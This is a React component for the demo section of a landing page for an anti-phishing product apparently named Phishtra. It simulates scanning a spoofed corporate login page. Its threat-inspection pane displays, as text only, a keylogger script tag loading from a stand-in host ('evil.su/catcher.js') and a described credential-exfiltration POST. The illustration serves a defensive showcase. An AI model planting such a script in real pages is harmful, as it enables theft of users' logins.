import { useState } from 'react';
import { motion } from 'framer-motion';
import { Terminal, ShieldAlert, ArrowRight, RefreshCw } from 'lucide-react';

export default function Viewport2Demo() {
  const [step, setStep] = useState<'idle' | 'scanning' | 'frozen'>('idle');

  const triggerScan = () => {
    setStep('scanning');
    setTimeout(() => {
      setStep('frozen');
    }, 2000);
  };

  const reset = () => {
    setStep('idle');
  };

  return (
    <div 
      id="demo"
      style={{ 
        height: '100vh', 
        width: '100vw',
        position: 'relative', 
        background: 'transparent', 
        display: 'flex', 
        flexDirection: 'column',
        alignItems: 'center', 
        justifyContent: 'center', 
        overflow: 'hidden',
        borderBottom: '1px solid var(--border-color)'
      }}
    >
      <div style={{ width: '1000px', display: 'flex', justifyContent: 'space-between', alignItems: 'flex-start', marginBottom: '40px', zIndex: 20 }}>
        <div style={{ display: 'flex', flexDirection: 'column', gap: '8px' }}>
          <h2 style={{ fontFamily: 'var(--font-heading)', fontSize: '32px', fontWeight: 800, color: 'var(--text-primary)', margin: 0, textTransform: 'uppercase' }}>
            See it in action.
          </h2>
          <p style={{ fontFamily: 'var(--font-mono)', fontSize: '12px', color: 'var(--text-secondary)', margin: 0 }}>
            Experience how Phishtra spots a fake login page in real-time before you can even type your password.
          </p>
        </div>
        {step === 'frozen' && (
          <button 
            onClick={reset}
            style={{ padding: '8px 16px', background: 'transparent', border: '1px solid #333', color: 'var(--primary)', fontFamily: 'var(--font-mono)', fontSize: '11px', cursor: 'pointer', display: 'flex', alignItems: 'center', gap: 8 }}
          >
            <RefreshCw size={12} /> RESET_SIMULATION
          </button>
        )}
      </div>

      {/* Simulator Container */}
      <div style={{ width: '1000px', height: '550px', position: 'relative', display: 'flex', gap: '24px', zIndex: 10 }}>
        
        {/* Browser Sandbox Card */}
        <div style={{ flex: 1.2, background: 'transparent', border: '1px solid var(--border-color)', borderRadius: '12px', overflow: 'hidden', display: 'flex', flexDirection: 'column', position: 'relative' }}>
          
          {/* Header */}
          <div style={{ height: '40px', background: 'transparent', display: 'flex', alignItems: 'center', padding: '0 16px', justifyItems: 'space-between', borderBottom: '1px solid #222' }}>
            <div style={{ display: 'flex', gap: '6px' }}>
              <div style={{ width: 10, height: 10, borderRadius: '50%', background: 'transparent' }} />
              <div style={{ width: 10, height: 10, borderRadius: '50%', background: 'transparent' }} />
              <div style={{ width: 10, height: 10, borderRadius: '50%', background: 'transparent' }} />
            </div>
            <div style={{ flex: 1, background: 'transparent', height: '24px', margin: '0 40px', borderRadius: '4px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '11px', color: 'var(--text-secondary)', fontFamily: 'var(--font-mono)' }}>
              https://secure.login.accounts-corporate-verif.net/auth
            </div>
          </div>

          {/* Browser Window Body */}
          <div style={{ flex: 1, background: 'transparent', display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center', padding: '40px', position: 'relative' }}>
            
            {/* The Login Panel */}
            <div style={{ width: '320px', display: 'flex', flexDirection: 'column', gap: '16px', opacity: step === 'frozen' ? 0.3 : 1, transition: 'opacity 0.3s' }}>
              <div style={{ width: 40, height: 40, background: 'transparent', borderRadius: '4px', marginBottom: 8 }} />
              <h3 style={{ fontFamily: 'var(--font-sans)', fontSize: '18px', fontWeight: 600, color: 'var(--text-primary)' }}>Sign in to continue</h3>
              
              <div style={{ display: 'flex', flexDirection: 'column', gap: '8px' }}>
                <input 
                  type="text" 
                  value="j.doe@corporate.com" 
                  readOnly
                  style={{ width: '100%', height: '40px', background: 'transparent', border: '1px solid #333', padding: '0 12px', color: 'var(--text-primary)', fontFamily: 'var(--font-mono)', fontSize: '13px' }} 
                />
                <input 
                  type="password" 
                  value="••••••••••••••" 
                  readOnly
                  style={{ width: '100%', height: '40px', background: 'transparent', border: '1px solid #333', padding: '0 12px', color: 'var(--text-primary)', fontFamily: 'var(--font-mono)', fontSize: '13px' }} 
                />
              </div>

              <button 
                onClick={triggerScan}
                disabled={step !== 'idle'}
                style={{ 
                  width: '100%', 
                  height: '40px', 
                  background: 'var(--primary)', 
                  color: '#000', 
                  fontFamily: 'var(--font-mono)', 
                  fontWeight: 800, 
                  border: 'none', 
                  cursor: step === 'idle' ? 'pointer' : 'default',
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center',
                  gap: 8
                }}
              >
                {step === 'idle' && <>AUTHENTICATE <ArrowRight size={14} /></>}
                {step === 'scanning' && <>DECONSTRUCTING_DOM...</>}
                {step === 'frozen' && <>STATE_FROZEN</>}
              </button>
            </div>

            {/* Scan animation lines */}
            {step === 'scanning' && (
              <motion.div 
                initial={{ top: 0 }}
                animate={{ top: '100%' }}
                transition={{ duration: 1.8, repeat: Infinity, ease: 'linear' }}
                style={{ position: 'absolute', left: 0, right: 0, height: '4px', background: 'var(--primary)', boxShadow: '0 0 15px var(--primary)', zIndex: 10 }}
              />
            )}

            {/* Threat indicator overlay */}
            {step === 'frozen' && (
              <motion.div 
                initial={{ opacity: 0, scale: 0.95 }}
                animate={{ opacity: 1, scale: 1 }}
                style={{ position: 'absolute', inset: 24, border: '2px solid var(--error)', background: 'rgba(255, 0, 60, 0.05)', display: 'flex', flexDirection: 'column', justifyContent: 'space-between', padding: 24 }}
              >
                <div style={{ display: 'flex', justifyItems: 'space-between', width: '100%' }}>
                  <span style={{ color: 'var(--error)', fontFamily: 'var(--font-mono)', fontWeight: 800, fontSize: '12px' }}>[ PHISH_VECTOR_INTERCEPTED ]</span>
                  <ShieldAlert color="var(--error)" size={20} className="pulse" />
                </div>
                
                <div style={{ fontFamily: 'var(--font-mono)', color: 'var(--error)', fontSize: '14px', background: 'transparent', padding: '16px', border: '1px solid var(--error)' }}>
                  LOCAL_AI_ACTION: BLOCK_CONNECTION_MUTATION
                </div>
              </motion.div>
            )}

          </div>
        </div>

        {/* Forensic Log / Payload Details Pane */}
        <div style={{ flex: 0.8, display: 'flex', flexDirection: 'column', gap: '20px' }}>
          
          <div style={{ background: 'transparent', border: '1px solid var(--border-color)', borderRadius: '12px', padding: '24px', flex: 1, display: 'flex', flexDirection: 'column', gap: '16px' }}>
            <div style={{ display: 'flex', alignItems: 'center', gap: '8px', color: 'var(--text-secondary)', borderBottom: '1px solid #222', paddingBottom: '12px' }}>
              <Terminal size={16} /> <span style={{ fontFamily: 'var(--font-mono)', fontSize: '12px' }}>THREAT_INSPECTION</span>
            </div>

            <div style={{ display: 'flex', flexDirection: 'column', gap: '12px', flex: 1 }}>
              {step === 'idle' && (
                <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'center', height: '100%', color: '#555', fontFamily: 'var(--font-mono)', fontSize: '12px', textAlign: 'center' }}>
                  AWAITING AUTHENTICATION EVENT TO DISSECT TRAFFIC
                </div>
              )}

              {step === 'scanning' && (
                <div style={{ display: 'flex', flexDirection: 'column', gap: 12, color: 'var(--primary)', fontFamily: 'var(--font-mono)', fontSize: '12px' }}>
                  <div>Analyzing URL metrics...</div>
                  <div>Inspecting DOM for anomalous input listeners...</div>
                  <div>Calculating feature vectors...</div>
                </div>
              )}

              {step === 'frozen' && (
                <div style={{ display: 'flex', flexDirection: 'column', gap: 12, fontFamily: 'var(--font-mono)', fontSize: '11px' }}>
                  <div style={{ borderLeft: '2px solid var(--error)', paddingLeft: 12 }}>
                    <div style={{ color: 'var(--error)', fontWeight: 800 }}>MALICIOUS_DOM_MUTATION</div>
                    <div style={{ color: 'var(--text-muted)', marginTop: 4 }}>Keylogger script injected on line 42:</div>
                    <div style={{ color: 'var(--text-primary)', background: 'transparent', padding: 6, marginTop: 4, overflowX: 'auto' }}>
                      {`<script src="https://evil.su/catcher.js"></script>`}
                    </div>
                  </div>

                  <div style={{ borderLeft: '2px solid var(--error)', paddingLeft: 12 }}>
                    <div style={{ color: 'var(--error)', fontWeight: 800 }}>DESTINATION_URL_SPOOF</div>
                    <div style={{ color: 'var(--text-muted)', marginTop: 4 }}>Domain matches zero-trust heuristics:</div>
                    <div style={{ color: 'var(--error)' }}>accounts-corporate-verif.net</div>
                  </div>

                  <div style={{ borderLeft: '2px solid var(--error)', paddingLeft: 12 }}>
                    <div style={{ color: 'var(--error)', fontWeight: 800 }}>INTERCEPTED_PAYLOAD</div>
                    <div style={{ color: 'var(--text-muted)', marginTop: 4 }}>Stolen credentials exfiltrating via POST request:</div>
                    <div style={{ color: 'var(--text-primary)', background: 'transparent', padding: 6, marginTop: 4 }}>
                      {"{ u: 'j.doe@corp...', p: '********' }"}
                    </div>
                  </div>
                </div>
              )}
            </div>

          </div>

        </div>

      </div>

    </div>
  );
}
